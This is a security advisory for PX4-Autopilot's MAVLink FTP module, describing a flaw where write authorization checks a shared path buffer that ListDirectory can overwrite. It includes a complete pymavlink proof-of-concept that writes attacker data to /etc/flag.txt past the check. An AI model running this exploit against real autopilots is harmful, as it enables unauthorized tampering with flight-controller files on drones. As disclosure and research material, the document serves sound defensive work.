# FTP

## Path/FD State Desynchronization in PX4 MAVLink FTP May Allow Unauthorized File Modification

### Overview

The MAVLink FTP implementation in PX4-Autopilot contains an authorization logic flaw in `src/modules/mavlink/mavlink_ftp.cpp`. A file opened via `kCmdOpenFileWO` is stored in the active session as `_session_info.fd`, but a later `kCmdWriteFile` authorizes the operation using the mutable shared path buffer `_work_buffer1` instead of the path originally associated with that file descriptor. Because other FTP requests such as `kCmdListDirectory` also overwrite `_work_buffer1`, the checked path and the actual write target can diverge. This state desynchronization may allow unauthorized file modification within the PX4-accessible filesystem. The affected code path is visible where `_workOpen()` stores the fd, `_workList()` rewrites `_work_buffer1`, and `_workWrite()` validates `_work_buffer1` before calling `::write(_session_info.fd, ...)`. 

### Affected Component

* **Project:** PX4-Autopilot
* **Source File:** `src/modules/mavlink/mavlink_ftp.cpp` 
* **Tested Version:** `v1.17.0-alpha1-1242-g693b3111ca`

### Vulnerability Type

* **CWE-863: Incorrect Authorization**

### POC

``` python
import struct
import time
from pymavlink import mavutil

# MAVLink FTP Opcodes
kCmdNone = 0
kCmdTerminateSession = 1
kCmdResetSessions = 2
kCmdListDirectory = 3
kCmdOpenFileRO = 4
kCmdReadFile = 5
kCmdCreateFile = 6
kCmdWriteFile = 7
kCmdRemoveFile = 8
kCmdCreateDirectory = 9
kCmdRemoveDirectory = 10
kCmdOpenFileWO = 11
kCmdTruncateFile = 12
kCmdRename = 13
kCmdCalcFileCRC32 = 14
kCmdBurstReadFile = 15

seq_num = 0

def pack_ftp_payload(session, opcode, size, req_opcode, burst_complete, offset, data):
    global seq_num
    # MAVLink FTP Payload Header: <H B B B B B B I
    # seq_number(2), session(1), opcode(1), size(1), req_opcode(1), burst_complete(1), padding(1), offset(4)
    header = struct.pack('<HBBBBBBI', seq_num, session, opcode, size, req_opcode, burst_complete, 0, offset)
    seq_num += 1
    
    if isinstance(data, str):
        data = data.encode('utf-8')
    
    # Pad data to 239 bytes
    padded_data = data + b'\x00' * (239 - len(data))
    # Convert to list of 251 integers as required by pymavlink's file_transfer_protocol_send
    return list(header + padded_data)

def send_ftp_cmd(master, session, opcode, offset, data):
    payload = pack_ftp_payload(session, opcode, len(data), 0, 0, offset, data)
    master.mav.file_transfer_protocol_send(
        0, # target_network
        master.target_system,
        master.target_component,
        payload
    )
    print(f"[+] Sent FTP Command (Opcode: {opcode})")

def main():
    print("[*] Connecting to PX4...")
    master = mavutil.mavlink_connection('udp:127.0.0.1:14540')
    master.wait_heartbeat(timeout=10)
    print("[+] Heartbeat received!")


    target_file = "/etc/flag.txt"
    print(f"\n[*] Step 1: Open target file: {target_file}")
    send_ftp_cmd(master, 0, kCmdOpenFileWO, 0, target_file)
    time.sleep(0.5)


    list_dir = "/log"
    print(f"[*] Step 2: Send ListDirectory to overwrite buffer with: {list_dir}")
    send_ftp_cmd(master, 0, kCmdListDirectory, 0, list_dir)
    time.sleep(0.5)


    malicious_data = b"PWNED BY MAVLINK FTP BYPASS\n"
    print("[*] Step 3: Write malicious data to bypass check...")
    send_ftp_cmd(master, 0, kCmdWriteFile, 0, malicious_data)
    time.sleep(0.5)

    print("\n[+] Exploit payload sequence completed!")
    print("[!] Please check your PX4 log outputs to observe the bypass trace.")

if __name__ == '__main__':
    main()

```


A video demonstrating the reproduction process and the observed behavior is available at: https://github.com/REYu6/PX4-vul/blob/main/MAVLink_FTP/MAVLink_FTP.mp4
